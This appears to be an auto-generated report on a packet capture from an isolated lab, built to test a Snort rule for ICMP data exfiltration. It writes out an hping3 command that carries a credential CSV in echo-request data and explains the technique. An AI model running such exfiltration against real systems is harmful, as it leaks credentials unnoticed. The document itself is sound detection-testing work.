# attack.pcap

<!-- Written by cyberlab 1.8.0 on 2026-12-05T20:55:12Z; regenerate with: cyberlab doc <lab> attack.pcap -->

Hping3 -1 -E exfil.csv -d 500 -c 12: CSV bytes in echo data; rule 1091203 fires.

| | |
|---|---|
| Mission | File exfiltration in ICMP echo-request data with hping3 (attack) vs ordinary pings (benign), for a Snort 3 rule |
| Standards | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) |
| Lab | `1091203.sg2_hping3_icmp_exfil` |
| Origin | **lab capture** |
| Created | 2026-12-05T20:55:11Z |
| Frames | 24 (ether, pcap) |
| Duration | 5.501314 seconds (first packet 2026-12-05 20:54:59.270806 UTC) |
| Size | 13416 bytes |
| SHA-256 | `11a32b37d6004b4497fccaf1eb58f526dc66acbfb1e01e2c0665e6c495712fdc` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.8.0 |

## Who is who

**Attacker `172.31.0.2`** (lab service `generator`, `snortg2/kali-tools:20261205`) attacks **Victim `172.31.0.1`** (lab service `victim`, `snortg2/kali-tools:20261205`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Attacker<br/>172.31.0.2<br/>service generator<br/>snortg2/kali-tools:20261205"]
    n1["Victim<br/>172.31.0.1<br/>service victim<br/>snortg2/kali-tools:20261205"]
  end
  n0 -- "12 frames" --> n1
  n1 -- "12 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
  class n0 attacker
  class n1 victim
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Attacker | `172.31.0.2` | `2e:e4:98:20:03:c0` | `generator` (`snortg2/kali-tools:20261205`) | 12 | 12 | Docker, while the lab ran |
| Victim | `172.31.0.1` | `da:40:44:78:f8:70` | `victim` (`snortg2/kali-tools:20261205`) | 12 | 12 | Docker, while the lab ran |

_The lab's `generator` service is the attacker and its `victim` service the victim: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) | Exfiltration Over Alternative Protocol: Exfiltration Over Unencrypted Non-C2 Protocol (attack.mitre.org/techniques/T1048/003/, fetched 2026-12-05) |

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** hping3(8) -1 (ICMP mode) -E <file> -d <size>: the data of each packet is read from the file → 12 echo requests of 500 bytes carrying a credential CSV

## What it contains

- **Protocol:** ICMP echo (IPv4)
- **Made for:** snort-rule-generator (unattended, issue #91 batch 2 writer snort-G2): test_rule.sh --attack/--benign, snort.sh probe
- **Mission scope:** ICMP data exfiltration (T1048.003) with hping3; kernel echo responder
- **Requested:** 2026-12-05: snort-G2 batch-2 writer request → attack.pcap, benign.pcap

### Exchange

24 of 24 frames, in order, from `tshark -n`: dashed arrows are sent by the victim, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Attacker<br/>172.31.0.2
  participant p1 as Victim<br/>172.31.0.1
  p0->>p1: [1] 0.000 s ICMP Echo (ping) request  id=0x0d00, seq=0/0, ttl=64
  p1-->>p0: [2] 0.000 s ICMP Echo (ping) reply    id=0x0d00, seq=0/0, ttl=64 (req…
  p0->>p1: [3] 0.500 s ICMP Echo (ping) request  id=0x0d00, seq=256/1, ttl=64
  p1-->>p0: [4] 0.500 s ICMP Echo (ping) reply    id=0x0d00, seq=256/1, ttl=64 (r…
  p0->>p1: [5] 1.000 s ICMP Echo (ping) request  id=0x0d00, seq=512/2, ttl=64
  p1-->>p0: [6] 1.000 s ICMP Echo (ping) reply    id=0x0d00, seq=512/2, ttl=64 (r…
  p0->>p1: [7] 1.500 s ICMP Echo (ping) request  id=0x0d00, seq=768/3, ttl=64
  p1-->>p0: [8] 1.500 s ICMP Echo (ping) reply    id=0x0d00, seq=768/3, ttl=64 (r…
  p0->>p1: [9] 2.000 s ICMP Echo (ping) request  id=0x0d00, seq=1024/4, ttl=64
  p1-->>p0: [10] 2.000 s ICMP Echo (ping) reply    id=0x0d00, seq=1024/4, ttl=64 …
  p0->>p1: [11] 2.501 s ICMP Echo (ping) request  id=0x0d00, seq=1280/5, ttl=64
  p1-->>p0: [12] 2.501 s ICMP Echo (ping) reply    id=0x0d00, seq=1280/5, ttl=64 …
  p0->>p1: [13] 3.001 s ICMP Echo (ping) request  id=0x0d00, seq=1536/6, ttl=64
  p1-->>p0: [14] 3.001 s ICMP Echo (ping) reply    id=0x0d00, seq=1536/6, ttl=64 …
  p0->>p1: [15] 3.501 s ICMP Echo (ping) request  id=0x0d00, seq=1792/7, ttl=64
  p1-->>p0: [16] 3.501 s ICMP Echo (ping) reply    id=0x0d00, seq=1792/7, ttl=64 …
  p0->>p1: [17] 4.001 s ICMP Echo (ping) request  id=0x0d00, seq=2048/8, ttl=64
  p1-->>p0: [18] 4.001 s ICMP Echo (ping) reply    id=0x0d00, seq=2048/8, ttl=64 …
  p0->>p1: [19] 4.501 s ICMP Echo (ping) request  id=0x0d00, seq=2304/9, ttl=64
  p1-->>p0: [20] 4.501 s ICMP Echo (ping) reply    id=0x0d00, seq=2304/9, ttl=64 …
  p0->>p1: [21] 5.001 s ICMP Echo (ping) request  id=0x0d00, seq=2560/10, ttl=64
  p1-->>p0: [22] 5.001 s ICMP Echo (ping) reply    id=0x0d00, seq=2560/10, ttl=64…
  p0->>p1: [23] 5.501 s ICMP Echo (ping) request  id=0x0d00, seq=2816/11, ttl=64
  p1-->>p0: [24] 5.501 s ICMP Echo (ping) reply    id=0x0d00, seq=2816/11, ttl=64…
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 0.2 s, all directions"
  x-axis "seconds since the first frame" ["0", "0.2", "0.4", "0.6", "0.8", "1", "1.2", "1.4", "1.6", "1.8", "2", "2.2", "2.4", "2.6", "2.8", "3", "3.2", "3.4", "3.6", "3.8", "4", "4.2", "4.4", "4.6", "4.8", "5", "5.2", "5.4"]
  y-axis "frames"
  bar [2, 0, 2, 0, 0, 2, 0, 2, 0, 0, 2, 0, 2, 0, 0, 2, 0, 2, 0, 0, 2, 0, 2, 0, 0, 2, 0, 2]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "ICMP" : 24
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:24 bytes:13008
  ip                                     frames:24 bytes:13008
    icmp                                 frames:24 bytes:13008
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.31.0.2           <-> 172.31.0.1                12 6504 bytes      12 6504 bytes      24 13 kB         0.000000000         5.5013
```

Packets (`tshark -n -r attack.pcap`):

```text
    1   0.000000   172.31.0.2 → 172.31.0.1   ICMP 542 Echo (ping) request  id=0x0d00, seq=0/0, ttl=64
    2   0.000024   172.31.0.1 → 172.31.0.2   ICMP 542 Echo (ping) reply    id=0x0d00, seq=0/0, ttl=64 (request in 1)
    3   0.500135   172.31.0.2 → 172.31.0.1   ICMP 542 Echo (ping) request  id=0x0d00, seq=256/1, ttl=64
    4   0.500166   172.31.0.1 → 172.31.0.2   ICMP 542 Echo (ping) reply    id=0x0d00, seq=256/1, ttl=64 (request in 3)
    5   1.000260   172.31.0.2 → 172.31.0.1   ICMP 542 Echo (ping) request  id=0x0d00, seq=512/2, ttl=64
    6   1.000287   172.31.0.1 → 172.31.0.2   ICMP 542 Echo (ping) reply    id=0x0d00, seq=512/2, ttl=64 (request in 5)
    7   1.500361   172.31.0.2 → 172.31.0.1   ICMP 542 Echo (ping) request  id=0x0d00, seq=768/3, ttl=64
    8   1.500380   172.31.0.1 → 172.31.0.2   ICMP 542 Echo (ping) reply    id=0x0d00, seq=768/3, ttl=64 (request in 7)
    9   2.000451   172.31.0.2 → 172.31.0.1   ICMP 542 Echo (ping) request  id=0x0d00, seq=1024/4, ttl=64
   10   2.000473   172.31.0.1 → 172.31.0.2   ICMP 542 Echo (ping) reply    id=0x0d00, seq=1024/4, ttl=64 (request in 9)
   11   2.500570   172.31.0.2 → 172.31.0.1   ICMP 542 Echo (ping) request  id=0x0d00, seq=1280/5, ttl=64
   12   2.500599   172.31.0.1 → 172.31.0.2   ICMP 542 Echo (ping) reply    id=0x0d00, seq=1280/5, ttl=64 (request in 11)
   13   3.000697   172.31.0.2 → 172.31.0.1   ICMP 542 Echo (ping) request  id=0x0d00, seq=1536/6, ttl=64
   14   3.000738   172.31.0.1 → 172.31.0.2   ICMP 542 Echo (ping) reply    id=0x0d00, seq=1536/6, ttl=64 (request in 13)
   15   3.500845   172.31.0.2 → 172.31.0.1   ICMP 542 Echo (ping) request  id=0x0d00, seq=1792/7, ttl=64
   16   3.500874   172.31.0.1 → 172.31.0.2   ICMP 542 Echo (ping) reply    id=0x0d00, seq=1792/7, ttl=64 (request in 15)
   17   4.000942   172.31.0.2 → 172.31.0.1   ICMP 542 Echo (ping) request  id=0x0d00, seq=2048/8, ttl=64
   18   4.000960   172.31.0.1 → 172.31.0.2   ICMP 542 Echo (ping) reply    id=0x0d00, seq=2048/8, ttl=64 (request in 17)
   19   4.501051   172.31.0.2 → 172.31.0.1   ICMP 542 Echo (ping) request  id=0x0d00, seq=2304/9, ttl=64
   20   4.501078   172.31.0.1 → 172.31.0.2   ICMP 542 Echo (ping) reply    id=0x0d00, seq=2304/9, ttl=64 (request in 19)
   21   5.001172   172.31.0.2 → 172.31.0.1   ICMP 542 Echo (ping) request  id=0x0d00, seq=2560/10, ttl=64
   22   5.001198   172.31.0.1 → 172.31.0.2   ICMP 542 Echo (ping) reply    id=0x0d00, seq=2560/10, ttl=64 (request in 21)
   23   5.501287   172.31.0.2 → 172.31.0.1   ICMP 542 Echo (ping) request  id=0x0d00, seq=2816/11, ttl=64
   24   5.501314   172.31.0.1 → 172.31.0.2   ICMP 542 Echo (ping) reply    id=0x0d00, seq=2816/11, ttl=64 (request in 23)
```

</details>

## Mechanism: ICMP exfiltration with hping3 (T1048.003)

**Who is who:** `generator` = compromised host running hping3 3.0.0-alpha-2 (Kali), `victim` = the receiving host whose kernel answers echo (the attacker reads the data from a capture). Addresses: see each `out/<trace>.md`.

```mermaid
sequenceDiagram
  participant H as hping3 -1 -E file -d 500
  participant R as receiver
  loop 12 packets, 0.5 s apart
    H->>R: ICMP echo request, data = next 500 bytes of the file
    R-->>H: echo reply (same data)
  end
```

A normal ping fills its data with a fixed pattern (Linux/BSD: timestamp then incrementing bytes; Windows: the alphabet). hping3 -E puts arbitrary file bytes there.

### In this trace

```mermaid
sequenceDiagram
  participant H as hping3
  participant R as receiver
  H->>R: 12 echo requests with CSV text
  R-->>H: replies
```

### References

- [MITRE ATT&CK T1048.003](https://attack.mitre.org/techniques/T1048/003/)
- [hping3 manual](https://linux.die.net/man/8/hping3)

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "icmp.type == 8 && data.data contains \"Passw0rd\"", "min": 3, "claim": "file content (credential CSV) carried in echo-request data"},
  {"filter": "icmp.type == 8", "min": 10, "claim": "12 echo requests (-c 12)"},
  {"filter": "icmp", "min": 10, "endpoints": 2}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 24 frames (1..2000)
- PASS 'icmp.type == 8 && data.data contains "Passw0rd"' matches 12 frame(s), expected 3..∞ [claim: file content (credential CSV) carried in echo-request data]
- PASS 'icmp.type == 8' matches 12 frame(s), expected 10..∞ [claim: 12 echo requests (-c 12)]
- PASS 'icmp' matches 24 frame(s), expected 10..∞; 2 distinct source(s), expected >= 2

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode attack"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/attack.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 5 checks, PASS"]
  s6["out/attack.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — the real tool runs in a lab container (real stack timing and framing)
- **Server/client:** snortg2/kali-tools:20261205 (Kali rolling @sha256:84f3e265…, packages pinned in ../../img/Dockerfile) for victim and generator
- **Command:** `cyberlab run <lab> attack`
- **Environment:** `MODE=attack`, `PCAP=attack`, `CYBERLAB_TIMEOUT=300`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/attack.pcap icmp` (network of `service:victim`) |
| generator | `snortg2/kali-tools:20261205` | `bash /lab/gen.sh victim attack` |
| victim | `snortg2/kali-tools:20261205` | `bash /lab/victim.sh attack` |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `snortg2/kali-tools:20261205` | `sha256:1b3a473103e2` | — | linux/arm64 |
| `cyberlab/tools:local` | `sha256:38d34b50f18b` | built locally (rebuild it from its Dockerfile) | linux/arm64 |

- **Tools image:** `cyberlab/tools:local` `sha256:38d34b50f18b` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.2.1 on linux/aarch64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`docker-compose.yml`](../docker-compose.yml) | `eda361ac6abd3c7c…` | same |
| [`gen.sh`](../gen.sh) | `76b9a4bfdc284e3d…` | same |
| [`victim.sh`](../victim.sh) | `4730dc31a6086990…` | same |

Generator output (last 15 lines of [`attack.generator.log`](attack.generator.log)):

```text
12 packets transmitted, 12 packets received, 0% packet loss
round-trip min/avg/max = 0.5/1.1/2.5 ms
HPING 172.31.0.1 (eth0 172.31.0.1): icmp mode set, 28 headers + 500 data bytes
len=528 ip=172.31.0.1 ttl=64 id=26271 icmp_seq=0 rtt=0.8 ms
len=528 ip=172.31.0.1 ttl=64 id=26281 icmp_seq=1 rtt=0.7 ms
len=528 ip=172.31.0.1 ttl=64 id=26709 icmp_seq=2 rtt=2.5 ms
len=528 ip=172.31.0.1 ttl=64 id=26870 icmp_seq=3 rtt=1.4 ms
len=528 ip=172.31.0.1 ttl=64 id=27112 icmp_seq=4 rtt=1.3 ms
len=528 ip=172.31.0.1 ttl=64 id=27273 icmp_seq=5 rtt=1.2 ms
len=528 ip=172.31.0.1 ttl=64 id=27520 icmp_seq=6 rtt=1.1 ms
len=528 ip=172.31.0.1 ttl=64 id=27612 icmp_seq=7 rtt=1.0 ms
len=528 ip=172.31.0.1 ttl=64 id=27627 icmp_seq=8 rtt=0.8 ms
len=528 ip=172.31.0.1 ttl=64 id=27637 icmp_seq=9 rtt=0.7 ms
len=528 ip=172.31.0.1 ttl=64 id=27872 icmp_seq=10 rtt=0.6 ms
len=528 ip=172.31.0.1 ttl=64 id=27966 icmp_seq=11 rtt=0.5 ms
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.8.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`1091203.sg2_hping3_icmp_exfil`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> attack` with the copy as `<lab-dir>`. It regenerates `out/attack.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
